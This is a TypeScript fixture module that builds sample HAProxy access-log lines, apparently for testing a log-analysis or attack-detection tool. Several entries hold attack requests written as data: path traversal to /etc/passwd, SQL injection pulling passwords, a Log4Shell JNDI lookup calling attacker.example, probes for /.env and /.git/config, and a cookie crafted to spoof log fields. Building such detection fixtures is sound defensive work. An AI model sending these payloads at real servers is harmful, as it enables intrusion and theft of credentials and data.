/*
 * HAProxy's own log lines (#11387), as HAProxy writes them for `option
 * httplog` and `option httpslog`, and the lines beside them it writes for
 * other options: real shapes, made-up names and documentation addresses
 * (RFC 5737 and 3849).
 *
 *   %ci:%cp [%tr] %ft %b/%s %TR/%Tw/%Tc/%Tr/%Ta %ST %B %CC %CS %tsc %ac/%fc/%bc/%sc/%rc %sq/%bq %hr %hs %{+Q}r
 *
 * Not a test file itself (jest only collects *.test.ts).
 */

// The fields of an `option httplog` line, as HAProxy writes each.
export interface HaproxyLineFields {
  // %ci:%cp
  client: string;
  // [%tr]
  date: string;
  // %ft
  frontend: string;
  // %b/%s
  route: string;
  // %TR/%Tw/%Tc/%Tr/%Ta
  timers: string;
  // %ST
  status: string;
  // %B
  bytes: string;
  // %CC %CS
  cookies: string;
  // %tsc
  termination: string;
  // %ac/%fc/%bc/%sc/%rc
  connections: string;
  // %sq/%bq
  queues: string;
  // %hr %hs, each in braces and followed by a space; "" when nothing is captured.
  captures: string;
  // %{+Q}r
  request: string;
}

export const HAPROXY_LINE_FIELDS: HaproxyLineFields = {
  client: "203.0.113.7:51234",
  date: "[02/Dec/2026:15:51:47.120]",
  frontend: "www",
  route: "app/web1",
  timers: "0/0/1/12/13",
  status: "404",
  bytes: "162",
  cookies: "- -",
  termination: "----",
  connections: "3/3/0/0/0",
  queues: "0/0",
  captures: "",
  request: '"GET /.env HTTP/1.1"',
};

// An `option httplog` line, with no header before it: the journal's MESSAGE, a syslog receiver's message.
export function haproxyLine(fields: Partial<HaproxyLineFields> = {}): string {
  const line: HaproxyLineFields = { ...HAPROXY_LINE_FIELDS, ...fields };

  return [
    line.client,
    line.date,
    line.frontend,
    line.route,
    line.timers,
    line.status,
    line.bytes,
    line.cookies,
    line.termination,
    line.connections,
    `${line.queues} ${line.captures}${line.request}`,
  ].join(" ");
}

// The syslog header rsyslog writes before each line of /var/log/haproxy.log, as Debian and Ubuntu set it up.
export const RSYSLOG_HEADER: string = "Dec  2 15:51:47 lb1 haproxy[14389]: ";

// A request whose long injection HAProxy cut at its log's 1,024 characters, closing quote and all.
function cutInjection(): string {
  const start: string = `${haproxyLine({ status: "200", request: "" })}"GET /item?id=1%20union%20select%20password`;
  const end: string = "%20from%20users%20where%201=1%20and";
  const filler: string = ",col".repeat(
    Math.max(0, Math.floor((1024 - start.length - end.length) / 4)),
  );

  return `${start}${filler}${end}`;
}

export const HAPROXY_LINES: {
  manualExample: string;
  httpslog: string;
  pathTraversal: string;
  sqlInjectionServed: string;
  sqlInjectionErrored: string;
  log4ShellInUrl: string;
  sensitiveFileRefused: string;
  sensitiveFileDenied: string;
  sensitiveFileNoContent: string;
  sensitiveFileServed: string;
  ownAdminPageServed: string;
  cutInjection: string;
  cookieSpellsRequest: string;
  tcplog: string;
  clf: string;
  healthCheck: string;
} = {
  /*
   * HAProxy's configuration manual's own example of option httplog (8.2.3),
   * as its syslog writes it: the Host header captured, no response header.
   */
  manualExample:
    'Feb  6 12:14:14 localhost haproxy[14389]: 10.0.1.2:33317 [06/Feb/2009:12:14:14.655] http-in static/srv1 10/0/30/69/109 200 2750 - - ---- 1/1/1/1/0 0/0 {1wt.eu} {} "GET /index.html HTTP/1.1"',
  // option httpslog (HAProxy 2.5+): the connection's TLS after the request.
  httpslog:
    '203.0.113.7:51234 [02/Dec/2026:15:51:47.120] www~ app/web1 0/0/1/12/13 404 162 - - ---- 3/3/0/0/0 0/0 "GET /.env HTTP/1.1" 0/0/0/0/0 shop.example/TLSv1.3/TLS_AES_256_GCM_SHA384',
  pathTraversal: `${RSYSLOG_HEADER}${haproxyLine({
    frontend: "www~",
    request: '"GET /static/../../etc/passwd HTTP/1.1"',
  })}`,
  sqlInjectionServed: `${RSYSLOG_HEADER}${haproxyLine({
    status: "200",
    bytes: "5120",
    request: '"GET /item?id=1%27%20or%201%3D1 HTTP/1.1"',
  })}`,
  sqlInjectionErrored: `${RSYSLOG_HEADER}${haproxyLine({
    status: "500",
    request: '"POST /search?q=1%27+union+select+password+from+users HTTP/2.0"',
  })}`,
  log4ShellInUrl: `${RSYSLOG_HEADER}${haproxyLine({
    status: "400",
    request: '"GET /?x=${jndi:ldap://attacker.example/a} HTTP/1.1"',
  })}`,
  sensitiveFileRefused: `${RSYSLOG_HEADER}${haproxyLine()}`,
  // HAProxy's own deny rule: no server, PR--.
  sensitiveFileDenied: `${RSYSLOG_HEADER}${haproxyLine({
    route: "www/<NOSRV>",
    timers: "-1/-1/-1/-1/0",
    status: "403",
    bytes: "192",
    termination: "PR--",
    request: '"GET /.git/config HTTP/1.1"',
  })}`,
  sensitiveFileNoContent: `${RSYSLOG_HEADER}${haproxyLine({
    status: "204",
    bytes: "98",
  })}`,
  sensitiveFileServed: `${RSYSLOG_HEADER}${haproxyLine({
    status: "200",
    bytes: "1789",
  })}`,
  // A WordPress site's own admin page, which it serves.
  ownAdminPageServed: `${RSYSLOG_HEADER}${haproxyLine({
    status: "200",
    bytes: "4123",
    request: '"GET /wp-admin/ HTTP/1.1"',
  })}`,
  cutInjection: cutInjection(),
  /*
   * A cookie HAProxy captured, written as it was sent, that spells the
   * fields after it and a request of its own; the real request follows.
   */
  cookieSpellsRequest:
    '203.0.113.7:51234 [02/Dec/2026:15:51:47.120] www app/web1 0/0/1/12/13 200 162 a=b - ---- 1/1/1/1/0 0/0 "GET / HTTP/1.1" - ---- 3/3/0/0/0 0/0 "GET /../../etc/passwd HTTP/1.1"',
  // option tcplog, from a TCP frontend beside the HTTP ones: no request.
  tcplog:
    "203.0.113.7:51234 [02/Dec/2026:15:51:47.120] tcp-in mysql/db1 0/0/5007 212 -- 1/1/1/1/0 0/0",
  // option httplog clf: the common log format, HAProxy's fields after it.
  clf: `haproxy[14389]: 203.0.113.7 - - [02/Dec/2026:15:51:47 +0000] "GET /.env HTTP/1.1" 404 162 "" "" 51234 120 "www" "app" "web1" 0 0 1 12 13 "----" 3 3 0 0 0 0 0 "-" "-" "" ""`,
  // A request nobody attacked.
  healthCheck: `${RSYSLOG_HEADER}${haproxyLine({
    status: "200",
    request: '"GET /healthz HTTP/1.1"',
  })}`,
};
